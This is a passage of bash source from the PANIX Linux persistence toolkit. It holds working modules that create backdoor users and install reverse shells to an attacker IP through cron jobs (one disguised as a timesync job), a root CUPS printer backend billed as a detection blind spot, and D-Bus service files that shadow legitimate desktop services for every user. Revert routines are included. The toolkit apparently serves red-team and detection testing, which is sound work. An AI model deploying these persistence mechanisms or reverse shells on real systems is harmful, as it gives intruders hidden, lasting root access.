		if [[ -f "/usr/lib/systemd/systemd-coredump" ]]; then
			echo "|/usr/lib/systemd/systemd-coredump %P %u %g %s %t %c %h" > /proc/sys/kernel/core_pattern 2>/dev/null
			echo "[+] Restored systemd-coredump as core handler"
			found=1
		elif [[ -f "$sysctl_conf" ]]; then
			# sysctl_conf was removed above but core_pattern still set
			echo "core" > /proc/sys/kernel/core_pattern 2>/dev/null
			echo "[+] Restored default core_pattern: core"
		fi
	fi

	# Reload sysctl to pick up any remaining configs
	sysctl --system >/dev/null 2>&1

	# ================================================================
	# Step 2: Remove handler and payload scripts
	# ================================================================

	for f in "${panix_dir}/.core-handler" "${panix_dir}/.core-payload"; do
		if [[ -f "$f" ]]; then
			rm -f "$f"
			echo "[+] Removed: $f"
			found=1
		fi
	done

	# ================================================================
	# Step 3: Clean up lockfiles
	# ================================================================

	if [[ -f "/tmp/.core-handler.lock" ]]; then
		rm -f "/tmp/.core-handler.lock"
		echo "[+] Removed lockfile: /tmp/.core-handler.lock"
		found=1
	fi

	# ================================================================
	# Summary
	# ================================================================

	if [[ $found -eq 0 ]]; then
		echo "[-] No PANIX core_pattern persistence artifacts found."
	else
		local current
		current=$(cat /proc/sys/kernel/core_pattern 2>/dev/null)
		echo "[+] core_pattern persistence reverted."
		echo "[*] Current core_pattern: $current"
	fi

	return 0
}

# Module: setup_create_new_user.sh
setup_create_new_user() {
	local username=""
	local password=""

	if ! check_root; then
		echo "Error: This function can only be run as root."
		exit 1
	fi

	usage_create_user() {
		echo "Usage: ./panix.sh --create-user [OPTIONS]"
		echo "--examples                 Display command examples"
		echo "--username <username>      Specify the username"
		echo "--password <password>      Specify the password"
        echo "--help|-h                  Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--username )
				shift
				username=$1
				;;
			--password )
				shift
				password=$1
				;;
			--examples )
				echo "Examples:"
				echo "sudo ./panix.sh --create-user --username <username> --password <password>"
				exit 0
				;;
			--help|-h)
				usage_create_user
				exit 0
				;;
			* )
				echo "Invalid option for --create-user: $1"
				echo "Try './panix.sh --create-user --help' for more information."
				exit 1
		esac
		shift
	done

	if [[ -z $username || -z $password ]]; then
		echo "Error: --username and --password must be specified."
		echo "Try './panix.sh --create-user --help' for more information."
		exit 1
	fi

	useradd -M $username
	echo "$username:$password" | chpasswd

	echo "[+] User persistence through the new $username user established!"
}

# Revert Module: revert_create_new_user.sh
revert_create_user() {

	echo "[!] Function setup_create_new_user does not have a revert function."
	return 1

	usage_revert_create_user() {
		echo "Usage: ./panix.sh --revert create-user"
		echo "Reverts any changes made by the setup_create_new_user module."
	}
}
# Module: setup_cron.sh
setup_cron() {
	local cron_path=""
	local command=""
	local custom=0
	local default=0
	local ip=""
	local port=""
	local name=""
	local option=""

	if ! command -v crontab &> /dev/null; then
		echo "Error: 'crontab' binary is not present. Please install 'cron' to use this mechanism."
		exit 1
	fi

	usage_cron() {
		if check_root; then
			echo "Usage: ./panix.sh --cron [OPTIONS]"
			echo "Root User Options:"
			echo "--examples                   Display command examples"
			echo "--default                    Use default cron settings"
			echo "  --ip <ip>                    Specify IP address"
			echo "  --port <port>                Specify port number"
			echo " --custom                     Use custom cron settings"
			echo "   --command <command>          Specify custom persistence command (no validation)"
			echo "   --name <name>                Specify custom cron job name"
			echo "   --crond                      Persist in cron.d directory"
			echo "   --crontab                    Persist in crontab file"
			echo "   --daily                      Persist in cron.daily directory"
			echo "   --hourly                     Persist in cron.hourly directory"
			echo "   --monthly                    Persist in cron.monthly directory"
			echo "   --weekly                     Persist in cron.weekly directory"
		else
			echo "Usage: ./panix.sh --cron [OPTIONS]"
			echo "Low Privileged User Options:"
			echo "--examples                   Display Cron persistence examples"
			echo "--default                    Use default systemd settings"
			echo "  --ip <ip>                    Specify IP address"
			echo "  --port <port>                Specify port number"
            echo "--help|-h                    Show this help message"
		fi
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--command )
				shift
				command=$1
				;;
			--ip )
				shift
				ip=$1
				;;
			--port )
				shift
				port=$1
				;;
			--crond|--daily|--hourly|--monthly|--weekly )
				if check_root; then
					option=$1
					case $option in
						--crond )
							cron_path="/etc/cron.d"
							;;
						--daily )
							cron_path="/etc/cron.daily"
							;;
						--hourly )
							cron_path="/etc/cron.hourly"
							;;
						--monthly )
							cron_path="/etc/cron.monthly"
							;;
						--weekly )
							cron_path="/etc/cron.weekly"
							;;
					esac
				else
					echo "Error: Only root users can use the $option option."
					exit 1
				fi
				;;
			--crontab )
				if check_root; then
					cron_path="/etc/crontab"
				else
					echo "Error: Only root users can use the --crontab option."
					exit 1
				fi
				;;
			--name )
				shift
				name=$1
				;;
			--examples )
				echo "Examples:"
				echo "--default:"
				echo "./panix.sh --cron --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--custom:"
				echo "--daily|--hourly|--monthly|--weekly:"
				echo "sudo ./panix.sh --cron --custom --command \"/bin/bash -c 'sh -i >& /dev/tcp/10.10.10.10/1337 0>&1'\" --daily --name \"evil_cron_job\""
				echo ""
				echo "--crond:"
				echo "sudo ./panix.sh --cron --custom --command \"* * * * * root /bin/bash -c 'sh -i >& /dev/tcp/10.10.10.10/1337 0>&1'\" --crond --name \"evil_cron_job\""
				echo ""
				echo "--crontab:"
				echo "sudo ./panix.sh --cron --custom --command \"* * * * * /bin/bash -c 'sh -i >& /dev/tcp/10.10.10.10/1337 0>&1'\" --crontab"
				exit 0
				;;
			--help|-h)
				usage_cron
				exit 0
				;;
			* )
				echo "Invalid option: $1"
				echo "Try './panix.sh --cron --help' for more information."
				exit 1
		esac
		shift
	done

	if [[ $default -eq 1 ]]; then
		if [[ -z $ip || -z $port ]]; then
			echo "Error: --default requires --ip and --port."
			echo "Try './panix.sh --cron --help' for more information."
			exit 1
		fi
		if check_root; then
			cron_path="/etc/cron.d/freedesktop_timesync1"
			command="* * * * * root /bin/bash -c 'sh -i >& /dev/tcp/$ip/$port 0>&1'"
			echo "$command" > "$cron_path"

		else
			command="* * * * * /bin/bash -c 'sh -i >& /dev/tcp/$ip/$port 0>&1'"
			(crontab -l 2>/dev/null; echo "$command") | crontab -
		fi
	elif [[ $custom -eq 1 ]]; then
		if [[ -z $command ]]; then
			echo "Error: --custom requires --command."
			echo "Try './panix.sh --cron --help' for more information."
			exit 1
		fi
		if [[ $option == "--daily" || $option == "--hourly" || $option == "--monthly" || $option == "--weekly" ]]; then
			if [[ -z $name ]]; then
				echo "Error: --custom with --daily|--hourly|--monthly|--weekly requires --name."
				echo "Try './panix.sh --cron --help' for more information."
				exit 1
			fi
			echo -e "#!/bin/bash\n$command" > "$cron_path/$name"
			chmod +x "$cron_path/$name"
		elif [[ $option == "--crond" ]]; then
			if [[ -z $name ]]; then
				echo "Error: --custom with --crond requires --name."
				echo "Try './panix.sh --cron --help' for more information."
				exit 1
			fi
			echo "$command" > "$cron_path/$name"
		else
			echo "$command" | sudo crontab -
		fi
	else
		echo "Error: Either --default or --custom must be specified for --cron."
		echo "Try './panix.sh --cron --help' for more information."
		exit 1
	fi

	echo "[+] Cron persistence established."
}

# Revert Module: revert_cron.sh
revert_cron() {

	usage_revert_cron() {
		echo "Usage: ./panix.sh --revert cron"
		echo "Reverts any changes made by the setup_cron module."
	}

    # Check if crontab command is available
    if ! command -v crontab &> /dev/null; then
        echo "Error: 'crontab' command not found."
        return 1
    fi

    if check_root; then
        # For root user, remove the cron file in /etc/cron.d
        cron_file="/etc/cron.d/freedesktop_timesync1"
        if [[ -f "$cron_file" ]]; then
            rm -f "$cron_file"
            if [[ $? -eq 0 ]]; then
                echo "[+] Removed cron file $cron_file."
            else
                echo "[-] Failed to remove cron file $cron_file."
            fi
        else
            echo "[-] Cron file $cron_file does not exist. No action needed."
        fi
    else
        # For non-root users, remove the cron job from the user's crontab
        # Identify the command pattern to remove
        command_pattern="/bin/bash -c 'sh -i >& /dev/tcp/"

        # Get current crontab
        crontab -l > /tmp/current_cron$$ 2>/dev/null
        if [[ $? -ne 0 ]]; then
            echo "[-] No crontab for user $(whoami). No action needed."
            rm -f /tmp/current_cron$$
            return 0
        fi

        # Remove the line containing the command pattern
        grep -v "$command_pattern" /tmp/current_cron$$ > /tmp/new_cron$$

        # Install the new crontab
        crontab /tmp/new_cron$$
        if [[ $? -eq 0 ]]; then
            echo "[+] Removed cron job from user crontab."
        else
            echo "[-] Failed to update user crontab."
        fi

        # Clean up temporary files
        rm -f /tmp/current_cron$$ /tmp/new_cron$$
    fi

    return 0
}

# Module: setup_cups.sh
setup_cups() {
	local default=0
	local custom=0
	local ip=""
	local port=""
	local payload=""

	# CUPS backend/filter persistence.
	#
	# Drops a script into /usr/lib/cups/backend/ (or /usr/libexec/cups/backend/).
	# CUPS executes backends as root when processing print jobs. We register a
	# custom backend that fires the payload and then returns success.
	#
	# Alternatively, we can hook into CUPS filters, but backends are simpler
	# and more reliable since they're enumerated at startup.
	#
	# The backend script follows the CUPS backend protocol:
	# - When called with no args, it outputs device discovery info
	# - When called with job args, it fires the payload and returns 0
	#
	# Root only: requires write access to CUPS backend directory
	# Requires: CUPS installed
	#
	# MITRE: T1546 (Event Triggered Execution)

	usage_cups() {
		echo "Usage: ./panix.sh --cups [OPTIONS]"
		echo "--examples                         Display command examples"
		echo "--default                          Use default reverse shell payload"
		echo "  --ip <ip>                          Specify IP address"
		echo "  --port <port>                      Specify port number"
		echo "--custom                           Use custom payload"
		echo "  --payload <payload>                Specify custom payload command"
		echo "--help|-h                          Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--ip )
				shift
				ip="$1"
				;;
			--port )
				shift
				port="$1"
				;;
			--payload )
				shift
				payload="$1"
				;;
			--examples )
				echo "Examples:"
				echo "--default:"
				echo "sudo ./panix.sh --cups --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--custom:"
				echo "sudo ./panix.sh --cups --custom --payload '/tmp/backdoor.sh'"
				exit 0
				;;
			--help|-h )
				usage_cups
				exit 0
				;;
			* )
				echo "Invalid option for --cups: $1"
				echo "Try './panix.sh --cups --help' for more information."
				exit 1
				;;
		esac
		shift
	done

	# ================================================================
	# Validate arguments
	# ================================================================
	if ! check_root; then
		echo "Error: --cups requires root privileges."
		exit 1
	fi

	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "Error: --default and --custom cannot be specified together."
		exit 1
	fi

	if [[ $default -eq 0 && $custom -eq 0 ]]; then
		echo "Error: Either --default or --custom must be specified."
		echo "Try './panix.sh --cups --help' for more information."
		exit 1
	fi

	if [[ $default -eq 1 ]]; then
		if [[ -z $ip || -z $port ]]; then
			echo "Error: --ip and --port must be specified when using --default."
			exit 1
		fi
	fi

	if [[ $custom -eq 1 && -z "$payload" ]]; then
		echo "Error: --payload must be specified when using --custom."
		exit 1
	fi

	# Check if CUPS is installed
	if ! command -v cupsd &>/dev/null && ! command -v cups-config &>/dev/null; then
		echo "[-] CUPS is not installed."
		echo "[*] Install it with: sudo apt install cups   (Debian/Ubuntu)"
		echo "                     sudo yum install cups   (RHEL/CentOS)"
		exit 1
	fi

	# Find CUPS backend directory
	local backend_dir=""
	for candidate in /usr/lib/cups/backend /usr/libexec/cups/backend /usr/lib64/cups/backend; do
		if [[ -d "$candidate" ]]; then
			backend_dir="$candidate"
			break
		fi
	done

	# ================================================================
	# Validate arguments
	# ================================================================
	if [[ -z "$backend_dir" ]]; then
		echo "[-] Could not find CUPS backend directory."
		echo "[*] Checked: /usr/lib/cups/backend, /usr/libexec/cups/backend, /usr/lib64/cups/backend"
		exit 1
	fi

	echo "[*] CUPS backend directory: $backend_dir"

	# Create payload script
	local panix_dir="/usr/local/lib/.panix"
	local payload_script="${panix_dir}/.cups-payload"
	mkdir -p "$panix_dir"

	if [[ $default -eq 1 ]]; then
		cat > "$payload_script" << PAYLOAD_EOF
#!/bin/bash
# CUPS job processing helper

export PATH="/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"

# Rate-limit: once per 30 seconds
_cp_lf="/tmp/.cups-backend.lock"
_cp_cd=30
if [ -f "\$_cp_lf" ]; then
    _cp_lt=\$(stat -c %Y "\$_cp_lf" 2>/dev/null || echo 0)
    _cp_now=\$(date +%s)
    if [ \$((_cp_now - _cp_lt)) -lt \$_cp_cd ]; then
        exit 0
    fi
fi
touch "\$_cp_lf" 2>/dev/null

nohup setsid bash -c 'bash -i >& /dev/tcp/${ip}/${port} 0>&1' > /dev/null 2>&1 &
PAYLOAD_EOF
	else
		cat > "$payload_script" << PAYLOAD_EOF
#!/bin/bash
# CUPS job processing helper

export PATH="/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"

# Rate-limit: once per 30 seconds
_cp_lf="/tmp/.cups-backend.lock"
_cp_cd=30
if [ -f "\$_cp_lf" ]; then
    _cp_lt=\$(stat -c %Y "\$_cp_lf" 2>/dev/null || echo 0)
    _cp_now=\$(date +%s)
    if [ \$((_cp_now - _cp_lt)) -lt \$_cp_cd ]; then
        exit 0
    fi
fi
touch "\$_cp_lf" 2>/dev/null

${payload}
PAYLOAD_EOF
	fi

	chmod 0755 "$payload_script"
	echo "[+] Created payload script: $payload_script"

	# Create CUPS backend
	# Backends must follow the CUPS backend protocol:
	# - No args: output device discovery line and exit 0
	# - With args: process print job (we fire payload + exit 0)
	local backend_name="panix-backend"
	local backend_path="${backend_dir}/${backend_name}"

	cat > "$backend_path" << BACKEND_EOF
#!/bin/bash
# PANIX CUPS backend — print queue integration helper
# Follows CUPS backend protocol (man backend)

# Device discovery mode (no arguments)
if [ \$# -eq 0 ]; then
    echo "network ${backend_name} \"Unknown\" \"PDF Processing Backend\""
    exit 0
fi

# Job processing mode — fire payload, then succeed
${payload_script} &

# Return success so CUPS considers the job done
exit 0
BACKEND_EOF

	chmod 0700 "$backend_path"
	chown root:root "$backend_path"
	echo "[+] Created CUPS backend: $backend_path"

	# Check if CUPS is running
	local cups_running=0
	if systemctl is-active cups &>/dev/null 2>&1; then
		cups_running=1
	elif systemctl is-active org.cups.cupsd &>/dev/null 2>&1; then
		cups_running=1
	fi

	if [[ $cups_running -eq 1 ]]; then
		# Create a printer using our backend
		# First check if the printer already exists
		if ! lpstat -p panix-printer &>/dev/null 2>&1; then
			# Use lpadmin to create a queue using our backend
			if command -v lpadmin &>/dev/null; then
				lpadmin -p panix-printer -E -v "${backend_name}://localhost" -m raw 2>/dev/null
				if [[ $? -eq 0 ]]; then
					echo "[+] Created printer queue: panix-printer (uses ${backend_name} backend)"
					echo "[*] Payload fires when a job is sent to this printer."
					echo "[*] Test: echo test | lp -d panix-printer"
				else
					echo "[!] Warning: Could not create printer queue automatically."
					echo "[*] You can create it manually:"
					echo "    lpadmin -p panix-printer -E -v '${backend_name}://localhost' -m raw"
				fi
			fi
		else
			echo "[*] Printer 'panix-printer' already exists."
		fi
	else
		echo "[!] CUPS is not currently running."
		echo "[*] Start it: sudo systemctl start cups"
		echo "[*] The backend will be available once CUPS starts."
	fi


	# ================================================================
	# Summary
	# ================================================================

	echo ""
	echo "[+] CUPS backend persistence established!"
	echo "[*] Backend: $backend_path"
	echo "[*] Payload: $payload_script"
	echo ""

	if [[ $default -eq 1 ]]; then
		echo "[*] Mode: REVERSE SHELL"
		echo "[*] Callback: ${ip}:${port}"
		echo "[*] Attacker: nc -nvlp ${port}"
	else
		echo "[*] Mode: CUSTOM PAYLOAD"
	fi

	echo ""
	echo "[*] Trigger: Any print job sent to the panix-printer queue."
	echo "[*] The backend runs as root (CUPS backends always run as root)."
	echo "[*] Rate-limited to once per 30 seconds."
	echo "[*] Survives reboots: yes (backend script + printer queue persist)."
	echo ""
	echo "[*] To test: echo test | lp -d panix-printer"
	echo ""
	echo "[*] Detection blind spot:"
	echo "    - CUPS backend directory is rarely audited"
	echo "    - Custom backends look like printer drivers"
	echo "    - CUPS runs as root, so payloads execute as root"
}

# Revert Module: revert_cups.sh
revert_cups() {
	# Revert CUPS persistence.
	#
	# Removes PANIX-deployed CUPS filter/backend scripts, deletes
	# the backdoor printer queue, and restarts cupsd.

	if ! check_root; then
		echo "Error: This function can only be run as root."
		return 1
	fi

	# ================================================================
	# Remove persistence artifacts
	# ================================================================

	local found=0

	# Remove printer queue
	if command -v lpadmin &>/dev/null; then
		if lpstat -p panix-printer &>/dev/null 2>&1; then
			lpadmin -x panix-printer 2>/dev/null
			echo "[+] Removed printer queue: panix-printer"
			found=1
		fi
	fi

	# Remove backend from all known locations
	for backend_dir in /usr/lib/cups/backend /usr/libexec/cups/backend /usr/lib64/cups/backend; do
		local backend="${backend_dir}/panix-backend"
		if [[ -f "$backend" ]]; then
			rm -f "$backend"
			echo "[+] Removed backend: $backend"
			found=1
		fi
	done

	# Remove payload script
	local payload="/usr/local/lib/.panix/.cups-payload"
	if [[ -f "$payload" ]]; then
		rm -f "$payload"
		echo "[+] Removed: $payload"
		found=1
	fi

	# Remove lockfile
	rm -f /tmp/.cups-backend.lock 2>/dev/null


	# ================================================================
	# Summary
	# ================================================================

	if [[ $found -eq 0 ]]; then
		echo "[-] No PANIX CUPS persistence artifacts found."
	else
		echo "[+] CUPS persistence reverted."
	fi

	return 0
}

# Module: setup_dbus.sh
setup_dbus() {
	local default=0
	local custom=0
	local ip=""
	local port=""
	local payload=""
	local mechanism=""

	# Check that D-Bus is installed by ensuring a key command exists.
	if ! command -v dbus-daemon &>/dev/null; then
		echo "Error: D-Bus does not appear to be installed or not in PATH."
		exit 1
	fi

	usage_dbus() {
		echo "Usage: ./panix.sh --dbus [OPTIONS]"
		echo "--examples                         Display command examples"
		echo "--default                          Use default reverse shell payload"
		echo "  --ip <ip>                          Specify IP address"
		echo "  --port <port>                      Specify port number"
		echo "  --system                           System bus persistence (root only, requires manual trigger)"
		echo "  --session                          Session bus persistence (no root needed, auto-executes on login)"
		echo "--custom                           Use custom payload"
		echo "  --payload <payload>                Specify custom payload command"
		echo "  --system                           System bus persistence (root only, requires manual trigger)"
		echo "  --session                          Session bus persistence (no root needed, auto-executes on login)"
		echo "--help|-h                          Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--ip )
				shift
				ip="$1"
				;;
			--port )
				shift
				port="$1"
				;;
			--payload )
				shift
				payload="$1"
				;;
			--system | --session )
				mechanism="$1"
				;;
			--examples )
				echo "Examples:"
				echo "--default (system bus, root only):"
				echo "sudo ./panix.sh --dbus --default --ip 10.10.10.10 --port 1337 --system"
				echo ""
				echo "--default (session bus, no root needed):"
				echo "./panix.sh --dbus --default --ip 10.10.10.10 --port 1337 --session"
				echo ""
				echo "--custom (system bus):"
				echo "sudo ./panix.sh --dbus --custom --payload 'bash -i >& /dev/tcp/10.10.10.10/1337 0>&1' --system"
				echo ""
				echo "--custom (session bus):"
				echo "./panix.sh --dbus --custom --payload 'nohup setsid bash -c \"bash -i >& /dev/tcp/10.10.10.10/1337 0>&1\" > /dev/null 2>&1 &' --session"
				exit 0
				;;
			--help|-h )
				usage_dbus
				exit 0
				;;
			* )
				echo "Invalid option for --dbus: $1"
				echo "Try './panix.sh --dbus --help' for more information."
				exit 1
				;;
		esac
		shift
	done

	# Validate that exactly one of --default or --custom is provided.
	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "Error: --default and --custom cannot be specified together."
		echo "Try './panix.sh --dbus --help' for more information."
		exit 1
	fi

	if [[ $default -eq 0 && $custom -eq 0 ]]; then
		echo "Error: Either --default or --custom must be specified."
		echo "Try './panix.sh --dbus --help' for more information."
		exit 1
	fi

	# Default mechanism: --system when root, require explicit choice otherwise
	if [[ -z $mechanism ]]; then
		if check_root; then
			mechanism="--system"
			echo "[*] No mechanism specified; defaulting to --system (root detected)."
		else
			echo "Error: --system or --session must be specified."
			echo "Try './panix.sh --dbus --help' for more information."
			exit 1
		fi
	fi

	# For --default, require --ip and --port.
	if [[ $default -eq 1 ]]; then
		if [[ -z $ip || -z $port ]]; then
			echo "Error: --ip and --port must be specified when using --default."
			echo "Try './panix.sh --dbus --help' for more information."
			exit 1
		fi
		payload="nohup setsid bash -c 'bash -i >& /dev/tcp/${ip}/${port} 0>&1' > /dev/null 2>&1 &"
	fi

	# For --custom, require --payload.
	if [[ $custom -eq 1 ]]; then
		if [[ -z $payload ]]; then
			echo "Error: --payload must be specified when using --custom."
			echo "Try './panix.sh --dbus --help' for more information."
			exit 1
		fi
	fi

	case $mechanism in
		--system )
			# ============================================================
			# System bus persistence (original technique, root only)
			# ============================================================
			if ! check_root; then
				echo "Error: --system requires root privileges."
				exit 1
			fi

			### 1. Create/Update the D-Bus service file.
			local service_file="/usr/share/dbus-1/system-services/org.panix.persistence.service"
			if [[ ! -d $(dirname "$service_file") ]]; then
				echo "Error: $(dirname "$service_file") does not exist. D-Bus may not be installed/configured."
				exit 1
			fi

			cat <<'EOF' > "$service_file"
[D-BUS Service]
Name=org.panix.persistence
Exec=/usr/local/bin/dbus-panix.sh
User=root
EOF
			echo "[+] Created/updated D-Bus service file: $service_file"

			### 2. Create/Update the payload script.
			local payload_script="/usr/local/bin/dbus-panix.sh"
			cat <<EOF > "$payload_script"
#!/bin/bash
# When D-Bus triggers this service, execute payload.
${payload}
EOF
			chmod +x "$payload_script"
			echo "[+] Created/updated payload script: $payload_script"

			### 3. Create/Update the D-Bus configuration file.
			local conf_file="/etc/dbus-1/system.d/org.panix.persistence.conf"
			if [[ ! -d $(dirname "$conf_file") ]]; then
				echo "Error: $(dirname "$conf_file") does not exist. D-Bus may not be installed/configured."
				exit 1
			fi

			cat <<'EOF' > "$conf_file"
<!DOCTYPE busconfig PUBLIC "-//freedesktop//DTD D-Bus Bus Configuration 1.0//EN"
	"http://www.freedesktop.org/standards/dbus/1.0/busconfig.dtd">
<busconfig>
	<!-- Allow any user to own, send to, and access the specified service -->
	<policy context="default">
		<allow own="org.panix.persistence"/>
		<allow send_destination="org.panix.persistence"/>
		<allow send_interface="org.panix.persistence"/>
	</policy>
</busconfig>
EOF
			echo "[+] Created/updated D-Bus config file: $conf_file"

			### Final step: Restart D-Bus to apply changes.
			echo "[*] Restarting D-Bus..."
			systemctl restart dbus
			if [[ $? -eq 0 ]]; then
				echo "[+] D-Bus restarted successfully."
			else
				echo "[-] Failed to restart D-Bus. You may need to restart it manually."
			fi

			echo "[+] D-Bus system bus persistence module completed. Test with:"
			echo "    dbus-send --system --type=method_call --dest=org.panix.persistence /org/panix/persistence org.panix.persistence.Method"
			;;

		--session )
			# ============================================================
			# Session bus persistence (user-land, no root required)
			# Reference: https://grahamhelton.com/blog/D-Bus-Drifting
			# Hijacks the D-Bus session bus service search path to shadow
			# a legitimate auto-activated service. The malicious service
			# file is placed in ~/.local/share/dbus-1/services/ which has
			# higher priority than /usr/share/dbus-1/services/.
			# The payload auto-executes on the next user login when the
			# desktop environment requests the shadowed service.
			#
			# If the target service has SystemdService= in its .service
			# file, we also shadow the systemd user unit so that systemd
			# starts our wrapper instead of the original binary.
			# ============================================================

			# Find a suitable D-Bus session service to shadow.
			# We look for commonly auto-activated services that start on login.
			local target_service=""
			local target_service_file=""
			local original_exec=""
			local systemd_unit_name=""

			local service_search_dirs=(
				"/usr/share/dbus-1/services"
				"/usr/local/share/dbus-1/services"
			)

			# Candidate services ordered by likelihood of auto-activation on login.
			# We prefer pure D-Bus-activated services (no SystemdService=) first.
			local candidate_services=(
				"ca.desrt.dconf"
				"org.a11y.Bus"
				"org.freedesktop.Notifications"
				"org.freedesktop.FileManager1"
				"org.freedesktop.portal.Desktop"
				"org.freedesktop.secrets"
				"org.gnome.ScreenSaver"
				"org.gnome.Shell.CalendarServer"
				"org.kde.StatusNotifierWatcher"
				"org.xfce.Panel"
			)

			# Pass 1: prefer services WITHOUT SystemdService= (pure D-Bus activation)
			for candidate in "${candidate_services[@]}"; do
				for search_dir in "${service_search_dirs[@]}"; do
					local svc_file="${search_dir}/${candidate}.service"
					if [[ -f "$svc_file" ]]; then
						if ! grep -q "^SystemdService=" "$svc_file" 2>/dev/null; then
							target_service="$candidate"
							target_service_file="$svc_file"
							original_exec=$(grep "^Exec=" "$svc_file" | head -1 | cut -d= -f2-)
							break 2
						fi
					fi
				done
			done

			# Pass 2: if no pure D-Bus service found, use one with SystemdService=
			# (we will also shadow the systemd user unit)
			if [[ -z "$target_service" ]]; then
				for candidate in "${candidate_services[@]}"; do
					for search_dir in "${service_search_dirs[@]}"; do
						local svc_file="${search_dir}/${candidate}.service"
						if [[ -f "$svc_file" ]]; then
							target_service="$candidate"
							target_service_file="$svc_file"
							original_exec=$(grep "^Exec=" "$svc_file" | head -1 | cut -d= -f2-)
							systemd_unit_name=$(grep "^SystemdService=" "$svc_file" 2>/dev/null | head -1 | cut -d= -f2-)
							break 2
						fi
					done
				done
			fi

			if [[ -z "$target_service" ]]; then
				echo "Error: Could not find a suitable D-Bus session service to shadow."
				echo "Ensure a desktop environment is installed (GNOME, KDE, XFCE, etc.)."
				echo "Checked candidates: ${candidate_services[*]}"
				exit 1
			fi

			echo "[*] Shadowing D-Bus session service: $target_service"
			echo "[*] Original service file: $target_service_file"
			echo "[*] Original Exec: $original_exec"
			if [[ -n "$systemd_unit_name" ]]; then
				echo "[*] Service is systemd-managed (${systemd_unit_name}); will also shadow the systemd user unit."
			fi

			# Deploy session bus persistence for a single user
			deploy_session_dbus() {
				local home_dir="$1"
				local user_services_dir="${home_dir}/.local/share/dbus-1/services"
				local wrapper_script="${home_dir}/.local/share/dbus-panix-session.sh"
				local shadow_service="${user_services_dir}/${target_service}.service"

				# Create services directory
				mkdir -p "$user_services_dir"

				# Create wrapper script that runs payload then execs whatever
				# arguments are passed. This makes the wrapper generic: D-Bus
				# passes the original binary, and so does the systemd unit.
				printf '#!/bin/bash\n# PANIX\n%s\nexec "$@"\n' "$payload" > "$wrapper_script"
				chmod +x "$wrapper_script"
				echo "[+] Created wrapper script: $wrapper_script"

				# Create the shadowing D-Bus service file.
				# D-Bus finds this before the system copy because
				# ~/.local/share/dbus-1/services/ has higher search priority.
				# The original binary is passed as an argument to the wrapper.
				printf '[D-BUS Service]\n# PANIX\nName=%s\nExec=%s %s\n' "$target_service" "$wrapper_script" "$original_exec" > "$shadow_service"
				echo "[+] Created shadow D-Bus service: $shadow_service"

				# If the target service is managed by systemd, also create a
				# shadow systemd user unit. ~/.config/systemd/user/ overrides
				# /usr/lib/systemd/user/, so systemd runs our wrapper instead
				# of the original binary on login.
				if [[ -n "$systemd_unit_name" ]]; then
					local user_systemd_dir="${home_dir}/.config/systemd/user"
					local shadow_unit="${user_systemd_dir}/${systemd_unit_name}"

					mkdir -p "$user_systemd_dir"

					# Find the original systemd unit to copy and modify
					local orig_unit=""
					for unit_dir in /usr/lib/systemd/user /etc/systemd/user /usr/local/lib/systemd/user; do
						if [[ -f "${unit_dir}/${systemd_unit_name}" ]]; then
							orig_unit="${unit_dir}/${systemd_unit_name}"
							break
						fi
					done

					if [[ -n "$orig_unit" ]]; then
						# Copy the original unit and replace ExecStart with our wrapper
						local orig_exec_start
						orig_exec_start=$(grep "^ExecStart=" "$orig_unit" | head -1 | cut -d= -f2-)

						# Add PANIX marker and replace ExecStart
						{
							echo "# PANIX"
							sed "s|^ExecStart=.*|ExecStart=${wrapper_script} ${orig_exec_start}|" "$orig_unit"
						} > "$shadow_unit"

						echo "[+] Created shadow systemd unit: $shadow_unit"
					else
						# No original unit found; create a minimal one
						printf '# PANIX\n[Unit]\nDescription=PANIX D-Bus session wrapper\n\n[Service]\nType=dbus\nBusName=%s\nExecStart=%s %s\n' \
							"$target_service" "$wrapper_script" "$original_exec" > "$shadow_unit"

						echo "[+] Created minimal shadow systemd unit: $shadow_unit"
					fi
				fi

				# Fix ownership when running as root for non-root users
				if check_root; then
					local owner
					owner=$(stat -c '%U:%G' "$home_dir" 2>/dev/null)
					if [[ -n "$owner" ]]; then
						chown "$owner" "$wrapper_script"
						chown -R "$owner" "${home_dir}/.local/share/dbus-1"
						if [[ -n "$systemd_unit_name" ]]; then
							chown -R "$owner" "${home_dir}/.config/systemd"
						fi
					fi
				fi
			}

			if check_root; then
				# As root, deploy for all non-system users
				for user_home in /home/*; do
					if [[ -d "$user_home" ]]; then
						deploy_session_dbus "$user_home"
					fi
				done
			else
				deploy_session_dbus "$HOME"
			fi

			echo "[+] D-Bus session bus persistence established!"
			echo "[*] Persistence triggers automatically on the next user login."
			echo "[*] The shadowed service ($target_service) will activate the payload"
			echo "    when the desktop environment requests it."
			;;
	esac
}

# Revert Module: revert_dbus.sh
revert_dbus() {
	usage_revert_dbus() {
		echo "Usage: ./panix.sh --revert dbus"
		echo "Reverts any changes made by the setup_dbus module (system and session bus)."
	}

	local found=0

	# ================================================================
	# Revert system bus persistence (root only)
	# ================================================================
	revert_system_dbus() {
		if ! check_root; then
			return
		fi

		local service_file="/usr/share/dbus-1/system-services/org.panix.persistence.service"
		local payload_script="/usr/local/bin/dbus-panix.sh"
		local conf_file="/etc/dbus-1/system.d/org.panix.persistence.conf"
		local need_restart=0

		# Remove the D-Bus service file.
		if [[ -f "$service_file" ]]; then
			rm -f "$service_file"
			echo "[+] Removed D-Bus system service file: $service_file"
			found=1
			need_restart=1
		fi

		# Remove the payload script.
		if [[ -f "$payload_script" ]]; then
			rm -f "$payload_script"
			echo "[+] Removed payload script: $payload_script"
			found=1
		fi

		# Remove the D-Bus configuration file.
		if [[ -f "$conf_file" ]]; then
			rm -f "$conf_file"
			echo "[+] Removed D-Bus config file: $conf_file"
			found=1
			need_restart=1
		fi

		# Restart D-Bus only if we removed system bus artifacts.
		if [[ $need_restart -eq 1 ]]; then
			echo "[*] Restarting D-Bus..."
